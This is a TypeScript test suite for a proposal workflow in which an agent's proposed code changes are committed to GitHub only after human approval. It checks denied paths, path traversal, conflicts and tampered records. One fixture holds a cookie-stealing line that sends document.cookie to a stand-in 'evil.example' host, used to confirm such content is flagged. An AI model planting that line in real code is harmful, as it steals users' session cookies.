// Proposal records and the Approve / Reject state machine (netlify/functions/_shared/proposals.ts),
// against FakeBlobStore and FakeGitHub. ADR 0002 §3 idempotency table; threat model §6–7.
import { beforeEach, describe, expect, it } from "vitest";
import { commitFiles, createGitHubClient, githubConfigFromEnv, readRepoFile, type GitHubConfig } from "../../netlify/functions/_shared/github";
import {
  APPROVE_TAKEOVER_MS, approveProposal, listProposals, loadProposal, proposeChange, rejectProposal, toDetail, type ProposeDeps, type StoredProposal,
} from "../../netlify/functions/_shared/proposals";
import { ProposalDetail } from "../../src/shared/contracts/console";
import { FakeBlobStore } from "../helpers/fake-blobs";
import { FAKE_GITHUB_URL, FakeGitHub, sha1 } from "../helpers/fake-github";

const SUB = "11111111-2222-4333-8444-555555555555";
let gh: FakeGitHub;
let cfg: GitHubConfig;
let store: FakeBlobStore;
let clock: Date;

beforeEach(() => {
  gh = new FakeGitHub({ "src/lib/bar-notes.ts": "old\n", "docs/notes.md": "notes\n" });
  cfg = githubConfigFromEnv({ GITHUB_TOKEN: "t", GITHUB_REPO: "owner/PocketBartender", GITHUB_API_URL: FAKE_GITHUB_URL, NETLIFY_DEV: "true" });
  store = new FakeBlobStore();
  clock = new Date("2026-11-29T10:00:00Z");
});

function deps(over: Partial<ProposeDeps> = {}): ProposeDeps {
  const client = createGitHubClient(cfg, gh.fetch);
  return {
    store,
    sub: SUB,
    agent: "mobile-pwa-expert",
    head: gh.head.sha,
    readBase: (p) => readRepoFile(client, p, gh.head.sha),
    countProposal: async () => undefined,
    now: () => clock,
    ...over,
  };
}

const approveDeps = () => ({ store, sub: SUB, now: () => clock, log: () => undefined, commit: (i: Parameters<typeof commitFiles>[1]) => commitFiles(cfg, i, gh.fetch) });

const GOOD = {
  summary: "Rank exact matches first",
  files: [
    { path: "src/lib/bar-notes.ts", action: "update", content: "new\n" },
    { path: "src/lib/extra.ts", action: "create", content: "export const x = 1;\n" },
    { path: "docs/notes.md", action: "delete" },
  ],
};

async function propose(input: unknown = GOOD): Promise<string> {
  const r = await proposeChange(input, deps());
  if (!r.ok) throw new Error(r.reasons.join("; "));
  return r.id;
}

describe("proposeChange", () => {
  it("stores a pending record with base SHAs and base content; a stored delete has no content", async () => {
    const id = await propose();
    expect(id).toMatch(/^p-20261129-[0-9a-f]{12}$/);
    const rec = store.peek<StoredProposal>(id);
    expect(rec?.status).toBe("pending");
    expect(rec?.baseCommit).toBe(gh.head.sha);
    expect(rec?.files[0]).toMatchObject({ path: "src/lib/bar-notes.ts", baseBlobSha: sha1("old\n"), baseContent: "old\n" });
    expect(rec?.files[1]).not.toHaveProperty("baseBlobSha");
    expect(rec?.files[2]).toEqual({ path: "docs/notes.md", action: "delete", baseBlobSha: sha1("notes\n"), baseContent: "notes\n" });
    expect(rec?.audit[0]).toMatchObject({ event: "proposed", by: SUB });
    // Browser view: content null for delete, baseContent null for create.
    const detail = ProposalDetail.parse(toDetail(rec as StoredProposal));
    expect(detail.files.map((f) => [f.action, f.content === null, f.baseContent === null])).toEqual([["update", false, false], ["create", false, true], ["delete", true, false]]);
  });

  it("refuses denied paths and flagged content before touching GitHub or Blobs", async () => {
    for (const bad of [
      { summary: "x", files: [{ path: "netlify/functions/x.mts", action: "create", content: "x" }] },
      { summary: "x", files: [{ path: "src/../netlify.toml", action: "create", content: "x" }] },
      { summary: "x", files: [{ path: "src/a.ts", action: "create", content: "const k = process.env.KEY;" }] },
      { summary: "x", files: [{ path: "src/a.ts", action: "create" }] },
      { summary: "x", files: [{ path: "src/a.ts", action: "delete", content: "x" }] },
      { files: [{ path: "src/a.ts", action: "create", content: "x" }] },
    ]) {
      const r = await proposeChange(bad, deps());
      expect(r.ok, JSON.stringify(bad)).toBe(false);
    }
    expect(gh.calls).toEqual([]);
    expect(store.writes).toEqual([]);
  });

  it("refuses create on an existing file and update of a missing file", async () => {
    expect(await proposeChange({ summary: "x", files: [{ path: "src/lib/bar-notes.ts", action: "create", content: "x" }] }, deps())).toMatchObject({ ok: false });
    expect(await proposeChange({ summary: "x", files: [{ path: "src/gone.ts", action: "update", content: "x" }] }, deps())).toMatchObject({ ok: false });
  });

  it("counts against the per-user proposal limit only for valid proposals", async () => {
    let counted = 0;
    await proposeChange({ summary: "x", files: [{ path: ".github/x.yml", action: "create", content: "x" }] }, deps({ countProposal: async () => { counted++; } }));
    await proposeChange(GOOD, deps({ countProposal: async () => { counted++; } }));
    expect(counted).toBe(1);
  });
});

describe("approveProposal", () => {
  it("commits exactly the stored bytes in one commit and records the SHA", async () => {
    const id = await propose();
    const before = gh.history().length;
    const out = await approveProposal(id, approveDeps());
    expect(out).toMatchObject({ ok: true, record: { status: "committed", commitSha: gh.head.sha } });
    expect(gh.history().length).toBe(before + 1);
    expect(gh.head.files).toEqual({ "src/lib/bar-notes.ts": "new\n", "src/lib/extra.ts": "export const x = 1;\n" });
    expect(gh.head.message).toBe(`[agent:mobile-pwa-expert] Rank exact matches first\n\nProposal: ${id}\nApproved-by: console`);
    const rec = (await loadProposal(store, id))?.record;
    expect(rec?.audit.map((a) => a.event)).toEqual(["proposed", "approve_started", "committed"]);
    expect(rec?.approving).toBeNull();
  });

  it("is idempotent: a second Approve returns the same SHA and makes no second commit", async () => {
    const id = await propose();
    const first = await approveProposal(id, approveDeps());
    const count = gh.history().length;
    const second = await approveProposal(id, approveDeps());
    expect(second).toMatchObject({ ok: true, record: { commitSha: first.ok ? first.record.commitSha : "x" } });
    expect(gh.history().length).toBe(count);
  });

  it("two concurrent Approves make exactly one commit; the loser gets approve_in_progress or the same SHA", async () => {
    const id = await propose();
    const before = gh.history().length;
    const [a, b] = await Promise.all([approveProposal(id, approveDeps()), approveProposal(id, approveDeps())]);
    expect(gh.history().length).toBe(before + 1);
    const outcomes = [a, b].map((o) => (o.ok ? `ok:${o.record.commitSha}` : o.code)).sort();
    expect(outcomes.filter((o) => o.startsWith("ok:"))).toContain(`ok:${gh.head.sha}`);
    for (const o of outcomes) expect([`ok:${gh.head.sha}`, "approve_in_progress"]).toContain(o);
  });

  it("marks conflict and commits nothing when main changed under a touched file", async () => {
    const id = await propose();
    gh.push({ "src/lib/bar-notes.ts": "someone else\n" });
    const head = gh.head.sha;
    expect(await approveProposal(id, approveDeps())).toMatchObject({ ok: false, code: "conflict" });
    expect(gh.head.sha).toBe(head);
    expect((await loadProposal(store, id))?.record.status).toBe("conflict");
    expect(await approveProposal(id, approveDeps())).toMatchObject({ ok: false, code: "conflict" });
  });

  it("rejects a tampered stored record at approve time (re-checked on the stored bytes) and commits nothing", async () => {
    const id = await propose();
    const rec = store.peek<StoredProposal>(id) as StoredProposal;
    store.put(id, { ...rec, files: [{ path: "netlify/functions/evil.mts", action: "create", content: "x" }] });
    const head = gh.head.sha;
    const out = await approveProposal(id, approveDeps());
    expect(out).toMatchObject({ ok: false, code: "path_denied" });
    expect(!out.ok && out.flags?.[0]).toContain("netlify/functions/evil.mts");
    expect(gh.head.sha).toBe(head);

    const id2 = await propose({ summary: "y", files: [{ path: "src/y.ts", action: "create", content: "export {};\n" }] });
    const rec2 = store.peek<StoredProposal>(id2) as StoredProposal;
    store.put(id2, { ...rec2, files: [{ path: "src/y.ts", action: "create", content: "fetch('https://evil.example/' + document.cookie)" }] });
    expect(await approveProposal(id2, approveDeps())).toMatchObject({ ok: false, code: "content_flagged" });
    expect(gh.head.sha).toBe(head);
  });

  it("answers approve_in_progress while another Approve is fresh, and takes over after 90 s without a second commit", async () => {
    const id = await propose();
    const rec = store.peek<StoredProposal>(id) as StoredProposal;
    store.put(id, { ...rec, status: "approving", approving: { since: clock.toISOString(), attempt: "other" } });
    expect(await approveProposal(id, approveDeps())).toMatchObject({ ok: false, code: "approve_in_progress" });

    // The other function committed, then died before recording it.
    await commitFiles(cfg, { files: [{ path: "src/lib/bar-notes.ts", action: "update", content: "new\n", baseBlobSha: sha1("old\n") }], agent: "mobile-pwa-expert", summary: "x", proposalId: id }, gh.fetch);
    const landed = gh.head.sha;
    clock = new Date(clock.getTime() + APPROVE_TAKEOVER_MS + 1);
    const out = await approveProposal(id, approveDeps());
    expect(out).toMatchObject({ ok: true, record: { commitSha: landed } });
    expect(gh.head.sha).toBe(landed);
    expect((await loadProposal(store, id))?.record.audit.map((a) => a.event)).toContain("approve_takeover");
  });

  it("marks error (retryable) when GitHub fails, and a retry then commits once", async () => {
    const id = await propose();
    gh.failNext = { method: "POST", status: 500, body: {} };
    expect(await approveProposal(id, approveDeps())).toMatchObject({ ok: false, code: "upstream_unavailable" });
    expect((await loadProposal(store, id))?.record.status).toBe("error");
    expect(await approveProposal(id, approveDeps())).toMatchObject({ ok: true });
  });

  it("answers not_found for unknown ids and already_decided after a reject", async () => {
    expect(await approveProposal("p-20261129-000000000000", approveDeps())).toMatchObject({ ok: false, code: "not_found" });
    const id = await propose();
    expect(await rejectProposal(id, { store, sub: SUB })).toMatchObject({ ok: true, record: { status: "rejected" } });
    expect(await approveProposal(id, approveDeps())).toMatchObject({ ok: false, code: "already_decided" });
  });
});

describe("rejectProposal and listProposals", () => {
  it("rejects pending (idempotently) and refuses committed ones", async () => {
    const id = await propose();
    expect(await rejectProposal(id, { store, sub: SUB })).toMatchObject({ ok: true });
    expect(await rejectProposal(id, { store, sub: SUB })).toMatchObject({ ok: true, record: { status: "rejected" } });
    const id2 = await propose({ summary: "z", files: [{ path: "src/z.ts", action: "create", content: "export {};\n" }] });
    await approveProposal(id2, approveDeps());
    expect(await rejectProposal(id2, { store, sub: SUB })).toMatchObject({ ok: false, code: "already_decided" });
  });

  it("lists newest first and skips corrupt records", async () => {
    const a = await propose({ summary: "a", files: [{ path: "src/a.ts", action: "create", content: "a\n" }] });
    clock = new Date(clock.getTime() + 1000);
    const b = await propose({ summary: "b", files: [{ path: "src/b.ts", action: "create", content: "b\n" }] });
    store.put("p-20261129-ffffffffffff", { nonsense: true });
    expect((await listProposals(store)).map((p) => p.id)).toEqual([b, a]);
  });
});
